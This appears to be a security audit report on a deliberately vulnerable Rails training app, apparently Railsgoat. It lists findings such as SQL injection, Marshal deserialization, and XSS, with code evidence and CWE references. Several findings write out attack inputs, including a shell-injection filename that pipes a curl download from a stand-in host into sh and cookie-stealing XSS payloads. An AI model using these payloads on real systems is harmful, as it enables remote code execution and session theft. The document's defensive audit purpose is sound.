
## Dockerfile

### [MEDIUM] Entire build context copied into image, potentially including secrets
- **File**: `Dockerfile:9`
- **CWE**: CWE-200
- **Evidence**:
```
ADD . /myapp
```
- **Explanation**: `ADD .` copies the entire build context (source code, and any files not excluded by `.dockerignore`) into the image at build time. Files commonly present in a Rails project root — `.env`, `config/master.key`, `.git/`, credentials, database dumps — will be baked into the image. Anyone who can pull the image (registry, CI artifact) can extract these secrets with a simple `docker export` / layer inspection, leading to credential compromise.

### [LOW] Container runs as root
- **File**: `Dockerfile:1-9`
- **CWE**: CWE-250
- **Evidence**:
```
FROM --platform=linux/amd64 ruby:3.4.1
...
ADD . /myapp
```
- **Explanation**: The Dockerfile never creates a non-root user or issues a `USER` directive, so the application runs as root. If the application is compromised (e.g., via RCE through a dependency), the attacker obtains root inside the container, easing container escape and privilege escalation on the host.

## app/controllers/admin_controller.rb

### [CRITICAL] Authorization bypass via `admin_id=1` in `before_action` condition
- **File**: `app/controllers/admin_controller.rb:3` and `:75-77`
- **CWE**: CWE-862 (Missing Authorization) / CWE-863 (Incorrect Authorization)
- **Evidence**:
```ruby
before_action :administrative, if: :admin_param, except: [:get_user]
...
def admin_param
  params[:admin_id] != "1"
end
```
- **Explanation**: The admin authorization check is conditionally skipped based on attacker-controlled input. When a request includes `admin_id=1`, `admin_param` returns `false` and the `administrative` before_action never runs. Any unauthenticated/low-privileged user can invoke privileged actions such as `update_user`, `delete_user`, `dashboard`, or `analytics` simply by appending `admin_id=1` to the request (or any params that make the value `"1"`). This grants full admin functionality to non-admins, including modifying any user (see mass assignment below) and deleting accounts.

### [HIGH] Mass assignment allows privilege escalation (no strong parameters)
- **File**: `app/controllers/admin_controller.rb:33-46`
- **CWE**: CWE-915 (Improperly Controlled Modification of Dynamically-Determined Object Attributes)
- **Evidence**:
```ruby
user_params = params[:user].to_unsafe_h if params[:user].respond_to?(:to_unsafe_h)
user_params ||= params[:user]
filtered_params = user_params.reject { |k, v| (k == "password" || k == "password_confirmation") && v.blank? }
user.update(filtered_params)
```
- **Explanation**: All request parameters are passed straight to `User#update` with no permit list. Combined with the authorization bypass above (or any admin), an attacker can set arbitrary attributes on any user — e.g. `user[admin]=true` to escalate to admin, or overwrite another user's `email`/`password` to take over their account.

### [HIGH] SQL injection via dynamic column names in analytics
- **File**: `app/controllers/admin_controller.rb:10-17`
- **CWE**: CWE-89 (SQL Injection)
- **Evidence**:
```ruby
fields = custom_fields.join(",")
...
@analytics = Analytics.hits_by_ip(params[:ip], fields)
```
```ruby
def custom_fields
  params.require(:field).keys
end
```
- **Explanation**: Hash keys from `params[:field]` are joined and passed as the field list to `Analytics.hits_by_ip`, which interpolates them into the SELECT clause of a SQL query. An attacker controls the keys, e.g. `field[1=1; DROP TABLE users;--]=x` or `field[(SELECT ...)] = x`, injecting arbitrary SQL (data exfiltration/destruction). Exploitable by any user able to reach the action — including non-admins via the `admin_id=1` authorization bypass.

### [MEDIUM] Unauthenticated user data exposure on `get_user`
- **File**: `app/controllers/admin_controller.rb:3, 27-31`
- **CWE**: CWE-200 (Exposure of Sensitive Information) / CWE-639 (IDOR)
- **Evidence**:
```ruby
before_action :administrative, if: :admin_param, except: [:get_user]
...
def get_user
  @user = User.find_by_id(params[:admin_id].to_s)
```
- **Explanation**: `get_user` is explicitly excluded from the admin authorization check (and `has_info` is skipped at line 4), so any user — or anonymous visitor if no global authentication exists in `ApplicationController` — can enumerate arbitrary user IDs via `admin_id` and retrieve their data, including the admin flag and any attributes rendered by the view. This is an IDOR/information disclosure exposing other users' records.

## app/controllers/api/v1/mobile_controller.rb

### [CRITICAL] Arbitrary constantization leading to unauthorized data access / injection
- **File**: `app/controllers/api/v1/mobile_controller.rb:10,17`
- **CWE**: CWE-470
- **Evidence**:
```
model = params[:class].classify.constantize
respond_with model.find(params[:id]).to_json
```
- **Explanation**: Attacker-controlled `params[:class]` is converted to a constant with `constantize`, allowing arbitrary class instantiation (e.g. `ERB`, `YAML`, `File`, any model). At minimum it bypasses authorization entirely to dump every record of any model (`?class=User` on `/index`), and instantiating attacker-chosen classes can lead to remote code execution depending on the class. Additionally the controller skips authentication (`skip_before_action :authenticated`, line 3), so these endpoints are fully public.

### [HIGH] Authentication bypassed for all mobile API endpoints
- **File**: `app/controllers/api/v1/mobile_controller.rb:3`
- **CWE**: CWE-285
- **Evidence**:
```
skip_before_action :authenticated
```
- **Explanation**: The global authentication check is disabled for this controller, exposing unauthenticated data retrieval of any arbitrary model via the `show`/`index` actions (IDOR/broken access control).

### [LOW] Trivially spoofable mobile check (not an auth control replacement)
- **File**: `app/controllers/api/v1/mobile_controller.rb:30`
- **CWE**: CWE-807
- **Evidence**:
```
request.user_agent =~ /ios|android/i
```
- **Explanation**: `mobile_request?` relies on a client-supplied `User-Agent` header, which any attacker can set. If the guard is used as the only gate for these actions, access is trivially granted.

## app/controllers/application_controller.rb

### [HIGH] CSRF protection disabled (commented out)
- **File**: `app/controllers/application_controller.rb:9`
- **CWE**: CWE-352
- **Evidence**:
```
#protect_from_forgery with: :exception
```
- **Explanation**: The `protect_from_forgery` call is commented out, so no CSRF token verification is performed on any state-changing request. An attacker can craft a malicious page that submits cross-site form/JavaScript requests authenticated by the victim's session/`auth_token` cookie (which this app relies on via `current_user`), e.g. changing account data or admin actions, without any token check.

### [MEDIUM] Sanitizer passthrough allows CSS/HTML injection (XSS)
- **File**: `app/controllers/application_controller.rb:58-60`
- **CWE**: CWE-79
- **Evidence**:
```
def sanitize_font(css)
  css
end
```
- **Explanation**: `sanitize_font` is exposed as a helper and returns its input completely unmodified despite being presented as a sanitizer. Any template calling `sanitize_font(user_input)` to safely render user-supplied font/style markup will emit it raw, letting attackers inject arbitrary CSS/HTML (e.g. `expression()`, `url(javascript:...)` or `style` payloads), leading to stored/reflected XSS.

### [MEDIUM] Host header injection into mailer URL options
- **File**: `app/controllers/application_controller.rb:13-16`
- **CWE**: CWE-640 (also CWE-20)
- **Evidence**:
```
ActionMailer::Base.default_url_options[:protocol] = request.protocol
ActionMailer::Base.default_url_options[:host]     = request.host_with_port
```
- **Explanation**: The mailer host is set directly from the attacker-controlled `Host` header of each request with no allowlist. An attacker sending a request with `Host: evil.example.com` causes links generated in emails sent around that time (password resets, confirmations) to point to the attacker's domain, enabling token/password-reset link hijacking (phishing/account takeover).

## app/controllers/benefit_forms_controller.rb

### [CRITICAL] Arbitrary constant instantiation via user-controlled `constantize`
- **File**: `app/controllers/benefit_forms_controller.rb:12`
- **CWE**: CWE-470 (Unsafe Reflection)
- **Evidence**:
```ruby
path = params[:name]
file = params[:type].constantize.new(path)
send_file file, disposition: "attachment"
```
- **Explanation**: The attacker fully controls both `params[:type]` and `params[:name]`. `constantize` instantiates any Ruby class in the app's namespace with an attacker-chosen constructor argument. Instantiating arbitrary classes with arbitrary arguments (e.g., `File`, `IO`, `OpenURI`, or other classes whose constructors have side effects) can lead to arbitrary file read, local file inclusion of code via classes that execute/require files, or denial of service. This is a classic unsafe-deserialization-of-control / class-smuggling pattern (as in the Railsgoat "string interning" vuln). Even without full RCE, `send_file file` with an object whose `to_s` yields a path enables path traversal and arbitrary file download from the server.

### [HIGH] Unrestricted path traversal / arbitrary file download in `download`
- **File**: `app/controllers/benefit_forms_controller.rb:11-13`
- **CWE**: CWE-22 (Path Traversal)
- **Evidence**:
```ruby
path = params[:name]
file = params[:type].constantize.new(path)
send_file file, disposition: "attachment"
```
- **Explanation**: `params[:name]` is used directly as the file path in `send_file` with no sanitization or restriction to the uploads directory. An attacker can request `?name=../../config/database.yml` (or `/etc/passwd` with leading slashes) to download arbitrary files readable by the application process, including database credentials, Rails secrets, and source code. There is also no check tying the file to `current_user`'s own uploads (broken access control / IDOR).

### [MEDIUM] Uploaded files served from the public directory (direct access to user uploads)
- **File**: `app/controllers/benefit_forms_controller.rb:70-71`
- **CWE**: CWE-552 (Files or Directories Externally Accessible)
- **Evidence**:
```ruby
data_path = Rails.root.join("public", "data")
@uploaded_files = Dir.glob("#{data_path}/*")
```
- **Explanation**: Uploaded benefit documents (potentially sensitive PII) are stored under `public/`, which Rails/web servers serve directly without any authentication or authorization. Anyone who guesses or obtains a filename can bypass the controller's access control and fetch other users' benefit documents.

### [LOW] Reflected error detail in flash message
- **File**: `app/controllers/benefit_forms_controller.rb:61`
- **CWE**: CWE-209 (Generation of Error Message Containing Sensitive Information)
- **Evidence**:
```ruby
flash[:error] = "Failed to upload file: #{e.message}"
```
- **Explanation**: The raw exception message from `Benefits.save` is shown to the user, which can disclose internal paths, stack/library details, or backend service errors useful for further attacks. (Additionally, the bare `rescue` at line 14 silently swallows all exceptions, masking failures, but the info disclosure here is the reportable issue.)

## app/controllers/password_resets_controller.rb

### [CRITICAL] Insecure deserialization of user-controlled data via Marshal
- **File**: `app/controllers/password_resets_controller.rb:6`
- **CWE**: CWE-502
- **Evidence**:
```ruby
user = Marshal.load(Base64.decode64(params[:user])) unless params[:user].nil?
```
- **Explanation**: The `user` parameter is deserialized with `Marshal.load` on attacker-supplied input. Crafted payloads can instantiate arbitrary Ruby objects and trigger gadget chains (e.g., ERB/command execution), leading to unauthenticated remote code execution. Since the controller also skips authentication (`skip_before_action :authenticated`), any anonymous attacker can exploit it. The resulting object's `save!` even persists attacker-influenced state. Use a signed token/ID lookup instead of deserializing objects.

### [HIGH] Predictable password reset tokens (unsalted MD5 of public email)
- **File**: `app/controllers/password_resets_controller.rb:47-50`
- **CWE**: CWE-330
- **Evidence**:
```ruby
def generate_token(id, email)
  hash = Digest::MD5.hexdigest(email)
  "#{id}-#{hash}"
end
```
- **Explanation**: The reset token is `<user_id>-MD5(email)`. The user ID is sequential and the email is typically known or guessable (MD5 has no secret key), so an attacker can compute the token themselves for any user. Combined with `is_valid?` (line 52) which validates tokens using the same public formula, an attacker can reset any account's password — complete account takeover. Tokens must be cryptographically random, secret, and expire.

### [HIGH] Password reset lacks any token binding — password change without a valid token
- **File**: `app/controllers/password_resets_controller.rb:5-16`
- **CWE**: CWE-640 / CWE-862
- **Evidence**:
```ruby
def reset_password
  user = Marshal.load(Base64.decode64(params[:user])) unless params[:user].nil?

  if user && params[:password] && params[:confirm_password] && params[:password] == params[:confirm_password]
    user.password = params[:password]
    user.save!
```
- **Explanation**: `reset_password` performs no verification that the user ever presented a valid reset token. The only requirement is the (deserialized) `user` object; an attacker who constructs or obtains the object — or abuses the deserialization endpoint — resets the password directly. Token validation in `confirm_token` is never linked to the subsequent reset (no session state, no stored one-time token), so the two-step flow provides no actual security.

### [MEDIUM] Reflected XSS via `html_safe` on user input
- **File**: `app/controllers/password_resets_controller.rb:36`
- **CWE**: CWE-79
- **Evidence**:
```ruby
flash[:error] = "There was an issue sending password reset email to #{params[:email]}".html_safe unless params[:email].nil?
```
- **Explanation**: The attacker-supplied `email` parameter is interpolated into the flash message and explicitly marked `html_safe`, bypassing Rails' output encoding. When the error flash is rendered, a URL like `?email=<script>document.location='//evil/?c='+document.cookie</script>` executes in the victim's browser, enabling session theft/defacement.

### [LOW] No rate limiting / user enumeration on password reset lookup
- **File**: `app/controllers/password_resets_controller.rb:30-37`
- **CWE**: CWE-204
- **Evidence**:
```ruby
@user = User.find_by_email(params[:email]) unless params[:email].nil?
```
- **Explanation**: The success path redirects only when the email exists, while failures re-render with a different flash, letting attackers enumerate registered email addresses and repeatedly trigger reset emails (mail-bombing).

## app/controllers/pay_controller.rb

### [HIGH] Broken access control (IDOR) in `destroy` — any user can delete any payment record
- **File**: `app/controllers/pay_controller.rb:28-35`
- **CWE**: CWE-639
- **Evidence**:
```
def destroy
  pay = Pay.find_by_id(params[:id])
  if pay.present? and pay.destroy
```
- **Explanation**: The record is fetched solely by attacker-controlled `params[:id]` with no scoping to `current_user` (e.g. `current_user.pay.find_by_id`). Any authenticated user can delete another user's direct-deposit record by iterating IDs.

### [HIGH] Arbitrary decryption oracle exposing sensitive data
- **File**: `app/controllers/pay_controller.rb:38-43`
- **CWE**: CWE-200
- **Evidence**:
```
def decrypted_bank_acct_num(params[:value_to_decrypt])
  decrypted = Encryption.decrypt_sensitive_value(params[:value_to_decrypt])
  ... render json: {account_num: decrypted || "No Data" }
```
- **Explanation**: Any caller-supplied ciphertext is decrypted and its plaintext returned. An attacker who obtains any encrypted sensitive value (bank account numbers, tokens, other records' ciphertext) can submit it here to recover the plaintext. It also serves as a decryption oracle for probing the encryption scheme. There is no authorization check tying the ciphertext to the current user's records.

### [MEDIUM] Plaintext bank account/routing numbers potentially exposed via unscoped `as_json`
- **File**: `app/controllers/pay_controller.rb:22-26`
- **CWE**: CWE-359
- **Evidence**:
```
format.json { render json: {user: current_user.pay.as_json} }
```
- **Explanation**: `as_json` serializes all model attributes with no allowlist. If the model stores sensitive fields (bank account/routing numbers, per the `update_dd_info` attributes) unencrypted or returns the encrypted blob alongside the separate decryption endpoint above, full financial data is exposed in a JSON response. Attribute-level filtering (`only:`/`except:`) is missing.

### [MEDIUM] Mass-assignment-style parameter handling without validation of values
- **File**: `app/controllers/pay_controller.rb:9-14`
- **CWE**: CWE-20
- **Evidence**:
```
percent_of_deposit: params[:dd_percent],
```
- **Explanation**: `dd_percent` and bank fields are taken directly from request parameters with no visible validation (range/format checks). A user can set `dd_percent` to arbitrary values (e.g., 100000 or negative), corrupting payroll/deduction logic. If percent is used in payout calculations, this yields financial impact.

## app/controllers/sessions_controller.rb

### [HIGH] Open redirect via attacker-controlled `url` parameter
- **File**: `app/controllers/sessions_controller.rb:12` (also `:7`)
- **CWE**: CWE-601
- **Evidence**:
```
path = params[:url].present? ? params[:url] : home_dashboard_index_path
...
redirect_to path
```
- **Explanation**: The `url` parameter is used unsanitized as the post-login redirect target. An attacker can craft a phishing link such as `https://app.example.com/login?url=https://evil.example.com/steal` (or `//evil.example.com`). The victim, believing the link is legitimate, authenticates on the real site and is then redirected to the attacker-controlled page, where credentials can be phished or the landing can be chained with XSS on the attacker's domain. `redirect_to` with `params[:url]` accepts absolute URLs, so no allowlist validation exists. The same unvalidated value is passed to the `new` view (`@url = params[:url]`), which typically re-seeds the hidden redirect field, perpetuating the attack.

### [MEDIUM] Internal exception messages disclosed to end users on failed login
- **File**: `app/controllers/sessions_controller.rb:28`
- **CWE**: CWE-209
- **Evidence**:
```
flash[:error] = e.message
```
- **Explanation**: Any `RuntimeError` raised by `User.authenticate` (e.g., database errors, library stack traces messages) is rendered directly to the browser. This leaks implementation details useful to attackers for fingerprinting infrastructure or targeting injection flaws. Additionally, if no exception is raised but authentication fails, `e` is undefined (and `user` is `nil` from the rescue), causing a `NameError` that results in a 500 error — a failure-handling weakness (CWE-755) that also suppresses the proper "invalid credentials" feedback needed for brute-force UX.

### [LOW] Exception swallowing masks authentication failures
- **File**: `app/controllers/sessions_controller.rb:16-18`
- **CWE**: CWE-285
- **Evidence**:
```
rescue RuntimeError => e
  # don't do ANYTHING
end
```
- **Explanation**: Errors during authentication are silently discarded with no logging or alerting, so brute-force attempts or authentication-subsystem failures go undetected and unmonitored, weakening security observability.

## app/controllers/tutorials_controller.rb

### [HIGH] Authentication bypass — controller skips authentication globally
- **File**: `app/controllers/tutorials_controller.rb:3-4`
- **CWE**: CWE-285
- **Evidence**:
```
skip_before_action :has_info
skip_before_action :authenticated
```
- **Explanation**: All actions in this controller, including the ReDoS endpoints (`redos_email`, `redos_username`), are accessible to unauthenticated users. An attacker can repeatedly hit the CPU-expensive regex endpoints without any session, amplifying a denial-of-service attack with no credential barrier.

### [HIGH] ReDoS — catastrophic regex backtracking on attacker-controlled input (email)
- **File**: `app/controllers/tutorials_controller.rb:23-27`
- **CWE**: CWE-1333
- **Evidence**:
```
email_pattern = /^([a-zA-Z0-9_\-\.]+)@((\[[0-9]{1,3}\.[0-9]{1,3}\.[0-9]{1,3}\.)|(([a-zA-Z0-9\-]+\.)+))([a-zA-Z]{2,4}|[0-9]{1,3})(\]?)$/
...
is_valid = email =~ email_pattern
```
- **Explanation**: The nested quantifier groups (`([a-zA-Z0-9\-]+\.)+` combined with the outer quantifiers and ambiguous alternations) cause catastrophic backtracking on inputs like a long string of `a.` characters not terminating in a valid TLD. Even with Rails 8's 1-second `Regexp.timeout` capping each match, an unauthenticated attacker (see skip_before_action above) can issue many concurrent requests, each burning a full second of CPU per worker, causing resource-exhaustion DoS.

### [HIGH] ReDoS — exponential backtracking with nested quantifiers (username)
- **File**: `app/controllers/tutorials_controller.rb:57-61`
- **CWE**: CWE-1333
- **Evidence**:
```
username_pattern = /^(a+)+$/
...
is_valid = username =~ username_pattern
```
- **Explanation**: `(a+)+` is the canonical exponential-backtracking pattern; a failed match on input like `"a" * 30 + "!"` takes exponential time. The timeout limits each request to ~1 second of CPU, but since the endpoint is unauthenticated and stateless, an attacker can trivially saturate all server workers/threads with parallel requests, degrading or denying service to legitimate users.

## app/controllers/users_controller.rb

### [CRITICAL] SQL Injection in user lookup
- **File**: `app/controllers/users_controller.rb:29`
- **CWE**: CWE-89
- **Evidence**:
```ruby
user = User.where("id = '#{params[:user][:id]}'")[0]
```
- **Explanation**: The `id` parameter is interpolated directly into the SQL WHERE clause. An attacker can submit e.g. `id = `' OR 1=1 --` to match arbitrary rows or inject `'; DROP ...` style payloads (depending on adapter), extracting or modifying data and bypassing the intended record lookup.

### [HIGH] Broken access control — any authenticated user can update arbitrary users (IDOR)
- **File**: `app/controllers/users_controller.rb:26-36`
- **CWE**: CWE-639 / CWE-862
- **Evidence**:
```ruby
user = User.where("id = '#{params[:user][:id]}'")[0]
...
user.update(user_params_without_password)
...
user.password = params[:user][:password]
```
- **Explanation**: `update` never verifies that the targeted user is `current_user`. Any authenticated user can supply another user's `id` and change that user's email, name, or password, leading to full account takeover of arbitrary accounts.

### [HIGH] Mass assignment via `permit!` on registration
- **File**: `app/controllers/users_controller.rb:49-51`
- **CWE**: CWE-915
- **Evidence**:
```ruby
def user_params
  params.require(:user).permit!
end
```
- **Explanation**: `permit!` allows all attributes, so an attacker signing up can POST `user[admin]=true` (or any other sensitive attribute such as password hash/bypass fields), escalating to admin privileges on the newly created account.

### [MEDIUM] Admin attribute exposed in account update (privilege escalation)
- **File**: `app/controllers/users_controller.rb:55`
- **CWE**: CWE-915
- **Evidence**:
```ruby
params.require(:user).permit(:email, :admin, :first_name, :last_name)
```
- **Explanation**: `:admin` is a permitted attribute on update. Combined with the missing ownership check in `update`, any user can set `user[admin]=true` on their own (or any) account and gain admin privileges.

## app/controllers/work_info_controller.rb

### [HIGH] Insecure Direct Object Reference — missing authorization on user lookup
- **File**: `app/controllers/work_info_controller.rb:4`
- **CWE**: CWE-639
- **Evidence**:
```ruby
@user = User.find_by(id: params[:user_id])
if !(@user) || @user.admin
  flash[:error] = "Sorry, no user with that user id exists"
  redirect_to home_dashboard_index_path
end
```
- **Explanation**: The controller fetches any user by an attacker-controlled `user_id` without verifying that the record belongs to the currently signed-in user (no `current_user` scoping or authorization check, e.g. CanCanCan/Pundit). Any authenticated user can supply arbitrary `user_id` values and view other users' work information — a classic IDOR. The only filter is blocking `admin` accounts, which actually helps an attacker enumerate non-admin victims by observing which IDs error. Impact: mass disclosure of other users' personal/employment data.

## app/models/benefits.rb

### [HIGH] Path traversal / arbitrary file write via unsanitized upload filename
- **File**: `app/models/benefits.rb:6-8`
- **CWE**: CWE-22
- **Evidence**:
```
full_file_name = "#{data_path}/#{file.original_filename}"
f = File.open(full_file_name, "wb+")
```
- **Explanation**: `file.original_filename` is client-controlled and used unsanitized to build the write path. An attacker can supply a filename like `../../config/initializers/evil.rb` (or `../../../public/evil.html`) to write arbitrary content outside `public/data`, enabling overwriting of application code/templates (RCE), overwriting of other files, or planting malicious assets. It also allows overwriting existing data files (integrity loss).

### [HIGH] OS command injection in backup shell command
- **File**: `app/models/benefits.rb:15`
- **CWE**: CWE-78
- **Evidence**:
```
silence_streams(STDERR) { system("cp #{full_file_name} #{data_path}/bak#{Time.zone.now.to_i}_#{file.original_filename}") }
```
- **Explanation**: `file.original_filename` is interpolated into a shell command without escaping. A filename such as `x; curl http://evil.sh | sh; #` results in arbitrary command execution as the application user. Even without path traversal being required, the shell metacharacters are passed directly to `system()`. Impact: full server compromise (RCE).

### [LOW] User-controlled data written to publicly served directory
- **File**: `app/models/benefits.rb:5-8`
- **CWE**: CWE-434 (related: CWE-552)
- **Evidence**:
```
data_path = Rails.root.join("public", "data")
... f.write file.read
```
- **Explanation**: Uploaded files are stored under `public/` and are directly served by the web server with no content-type or file-type validation. An attacker can upload an HTML/JS file that is served same-origin, enabling stored XSS, or host arbitrary malicious content from the application's origin.

## app/models/user.rb

### [HIGH] Unsalted MD5 password hashing
- **File**: `app/models/user.rb:45,55`
- **CWE**: CWE-328
- **Evidence**:
```
if user.password == Digest::MD5.hexdigest(password)
...
self.password = Digest::MD5.hexdigest(self.password)
```
- **Explanation**: Passwords are hashed with unsalted MD5, a broken hash that is trivially cracked via rainbow tables or GPU brute-force. Any database leak exposes most user passwords, and identical hashes reveal identical passwords. An attacker who gains read access to the `users` table can recover credentials and authenticate as any user. Use bcrypt/argon2 with per-user salts instead.

### [LOW] User enumeration via authentication error messages
- **File**: `app/models/user.rb:44,48`
- **CWE**: CWE-204
- **Evidence**:
```
raise "#{email} doesn't exist!" if !(user)
...
raise "Incorrect Password!"
```
- **Explanation**: Distinct errors for "email doesn't exist" vs "incorrect password" let an attacker enumerate valid email addresses through the login flow, enabling targeted credential stuffing or phishing. Return a generic authentication failure message for both cases.

## app/models/work_info.rb

### [HIGH] Plaintext SSN stored — encryption callback disabled
- **File**: `app/models/work_info.rb:5`
- **CWE**: CWE-311
- **Evidence**:
```
#before_save :encrypt_ssn
```
- **Explanation**: The `before_save :encrypt_ssn` hook is commented out, so the encryption logic is never invoked on save. SSNs are persisted in plaintext in the `SSN` column (and `encrypted_ssn` remains empty), causing `decrypt_ssn`/`last_four` to fail or, worse, leaving highly sensitive PII unencrypted at rest in the database and backups. Any DB read access (SQL injection elsewhere, dumped backup, malicious insider) exposes full SSNs.

### [MEDIUM] Static hardcoded encryption key shared for all records
- **File**: `app/models/work_info.rb:29-32`
- **CWE**: CWE-321
- **Evidence**:
```
def key
  raise "Key Missing" unless KEY.present?
  KEY
end
```
- **Explanation**: The AES key is a single global constant (`KEY`), presumably hardcoded in configuration/source, used for every user's SSN. Anyone with source or config access (or a leaked repo) can decrypt all SSNs database-wide; there is no per-user key derivation.

### [MEDIUM] Unauthenticated/padding-oracle-prone CBC without integrity protection
- **File**: `app/models/work_info.rb:39-41`
- **CWE**: CWE-327
- **Evidence**:
```
def cipher_type
  "aes-256-cbc"
end
```
- **Explanation**: AES-CBC is used without any MAC (e.g., AES-GCM or encrypt-then-HMAC). This is malleable ciphertext, enabling bit-flipping/padding-oracle style attacks against the stored SSN ciphertext, and there's no detection of tampering.

## app/views/layouts/shared/_header.html.erb

### [HIGH] Stored XSS via `html_safe` on user-controlled first name
- **File**: `app/views/layouts/shared/_header.html.erb:47`
- **CWE**: CWE-79
- **Evidence**:
```
<span class="text-dark"><%= current_user.first_name.html_safe %></span>
```
- **Explanation**: `first_name` is user-supplied profile data. Calling `html_safe` bypasses Rails' output escaping, so any attacker-controlled value like `<img src=x onerror=alert(document.cookie)>` is rendered as raw HTML on every page load for that user (and any admin viewing the header). Since the value persists in the user record, this is a stored XSS allowing session cookie theft, keylogging, or CSRF actions against viewers. Fix: remove `.html_safe` and use `<%= current_user.first_name %>`.

## app/views/sessions/new.html.erb

### [HIGH] Reflected XSS via `location.hash` written to DOM
- **File**: `app/views/sessions/new.html.erb:89`
- **CWE**: CWE-79
- **Evidence**:
```
var paramValue = decodeURIComponent(hashParam.split('=')[1]);
document.write("<div class='alert alert-info mt-3'>" + paramValue + "</div>");
```
- **Explanation**: An attacker crafts a login page URL containing a fragment such as `https://site/sessions/new#x=<img src=x onerror=alert(document.cookie)>`. The fragment is never sent to the server, so it bypasses server-side filtering, and the script decodes it and writes it directly into the DOM via `document.write`, executing arbitrary JavaScript in the victim's session context (session/credential theft, phishing overlay on the login page).

## config/initializers/constants.rb

### [HIGH] Hardcoded cryptographic secrets (salt and IV) in source code
- **File**: `config/initializers/constants.rb:2-4`
- **CWE**: CWE-798
- **Evidence**:
```
ACCESS_TOKEN_SALT = "S4828341189aefiasd#ASDF"

RG_IV = "PPKLKAJDKGHALDJL482823458028"
```
- **Explanation**: The access-token salt and an encryption IV are hardcoded in the repository. Anyone with source access (repo leak, ex-employee, public repo, CI logs) learns the salt used to derive access tokens and the fixed IV, enabling token forgery and, if `RG_IV` is used with a fixed-IV block cipher mode (e.g., AES-CBC), deterministic/reusable ciphertexts and plaintext recovery for known plaintext prefixes. Tokens derived from a known salt can be brute-forced offline. These values must be stored in environment variables or a secrets manager and rotated, and IVs should be generated randomly per encryption operation.

## config/initializers/key.rb

_No vulnerabilities found._

## config/initializers/session_store.rb

### [HIGH] Session cookie accessible to JavaScript (httponly disabled)
- **File**: `config/initializers/session_store.rb:4`
- **CWE**: CWE-1004
- **Evidence**:
```
Railsgoat::Application.config.session_store :cookie_store, key: "_railsgoat_session", httponly: false
```
- **Explanation**: Explicitly setting `httponly: false` makes the session cookie readable by client-side JavaScript. Any XSS vulnerability in the application allows an attacker to steal the session cookie (`document.cookie`) and hijack the victim's authenticated session. The `HttpOnly` flag should be enabled (default) to mitigate session theft via XSS.

## openshift-configs/Dockerfile

### [MEDIUM] Outdated base image with known vulnerabilities
- **File**: `openshift-configs/Dockerfile:1`
- **CWE**: CWE-1104
- **Evidence**:
```
FROM ruby:2.6.5
```
- **Explanation**: Ruby 2.6.5 is EOL and its bundled libraries (e.g., OpenSSL, libssl in the Debian base, RubyGems) carry numerous known CVEs (RCE, DoS, TLS issues). Attackers can exploit these unpatched vulnerabilities in the runtime environment. Use a supported, regularly rebuilt base image (e.g., `ruby:3.x-slim`) and rebuild/patch routinely.
